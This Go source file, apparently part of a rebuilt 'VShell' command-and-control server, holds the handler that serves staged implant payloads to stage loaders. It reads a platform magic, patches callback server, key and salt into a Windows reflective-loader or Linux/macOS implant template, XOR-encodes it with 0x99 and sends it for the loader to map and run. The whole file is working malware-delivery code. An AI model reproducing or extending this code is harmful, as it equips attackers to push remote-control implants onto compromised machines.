package core

import (
	"bufio"
	"encoding/binary"
	"io"
	"net"
	"strconv"
	"strings"

	"vshell/rebuild/internal/dl"
	"vshell/rebuild/internal/logx"
	"vshell/rebuild/internal/model"
)

// stage 下载器协议（官方 4.9.3 排行实测）：
//
//	客户端（stage loader）连上监听端口后先发 40 字节：
//	  magic[6] = "w64   " / "l64   " / "a64   " / "m64   " ...（平台/架构）
//	  port[2]  = 大端端口（服务端不校验，忽略）
//	  host[32] = NUL 填充的地址（服务端不校验，忽略）
//	服务端按 magic 选完整载荷模板：
//	  windows_*  -> shellcode/<mode>_<arch>.exe（带配置槽的反射加载器）
//	  linux/*, darwin/* -> stageless/<mode>_<arch>
//	配置槽固定 d=30/h=10，server/type/vkey/salt 取当前监听器；整个文件逐字节 XOR 0x99
//	后原样写出并关连接。stage loader 收完、XOR 0x99 还原、直接映射执行。
//
// 注意：magic 的前 4 字节是 ASCII（例如 "w64 "），与正常 VShell 帧头
// （u32 小端长度，远小于 1MB）不可能碰撞，所以可在握手前用 Peek 安全分流。
const stageReqLen = 40

type stageTarget struct {
	kind string
	arch string
}

var stageArchs = map[string]stageTarget{
	"w64   ": {kind: "shellcode", arch: "windows_amd64.exe"},
	"w32   ": {kind: "shellcode", arch: "windows_i386.exe"},
	"l64   ": {kind: "stageless", arch: "linux_amd64"},
	"l32   ": {kind: "stageless", arch: "linux_i386"},
	"a64   ": {kind: "stageless", arch: "linux_arm64"},
	"a32   ": {kind: "stageless", arch: "linux_arm"},
	"d64   ": {kind: "stageless", arch: "darwin_amd64"},
	"m64   ": {kind: "stageless", arch: "darwin_arm64"},
}

var stagePrefixes = map[string]bool{
	"w64 ": true, "w32 ": true,
	"l64 ": true, "l32 ": true,
	"a64 ": true, "a32 ": true,
	"d64 ": true, "m64 ": true,
}

// tryServeStage 处理 stage loader 连接。返回 true 表示该连接已被 stage 协议接管。
func (s *Server) tryServeStage(ln *model.Listener, c net.Conn, br *bufio.Reader) bool {
	if ln.Mode != "tcp" && ln.Mode != "ws" {
		return false
	}
	head, err := br.Peek(4)
	if err != nil || !stagePrefixes[string(head)] {
		return false
	}
	hdr := make([]byte, stageReqLen)
	if _, err := io.ReadFull(br, hdr); err != nil {
		logx.Debugf("listener %d stage 请求头读取失败: %v", ln.Id, err)
		return true
	}
	magic := string(hdr[:6])
	tgt, ok := stageArchs[magic]
	if !ok {
		logx.Debugf("listener %d stage 未知 magic=%q", ln.Id, magic)
		return true
	}
	data, err := dl.Load(tgt.kind, ln.Mode, tgt.arch)
	if err != nil {
		logx.Debugf("listener %d stage 模板缺失 %s/%s: %v", ln.Id, tgt.kind, tgt.arch, err)
		return true
	}
	// 官方实测：回连配置里的 server 取请求头携带的 host:port（直连 stage 分支
	// 即使 ws 监听也是裸 host:port，不加 ws://）。
	port := int(binary.BigEndian.Uint16(hdr[6:8]))
	host := strings.TrimRight(string(hdr[8:40]), "\x00")
	server := host + ":" + strconv.Itoa(port)
	cfg := dl.CoreConfig{
		Server: server,
		Type:   ln.Mode,
		Vkey:   ln.Vkey,
		Proxy:  "",
		Salt:   ln.EncryptSalt,
		L:      false,
		E:      false,
		D:      30,
		H:      10,
	}
	if _, err := dl.PatchCore(data, cfg); err != nil {
		logx.Debugf("listener %d stage 写配置槽失败: %v", ln.Id, err)
		return true
	}
	for i := range data {
		data[i] ^= 0x99
	}
	n, werr := c.Write(data)
	logx.Debugf("listener %d stage 下发 magic=%q kind=%s arch=%s bytes=%d err=%v",
		ln.Id, magic, tgt.kind, tgt.arch, n, werr)
	return true
}
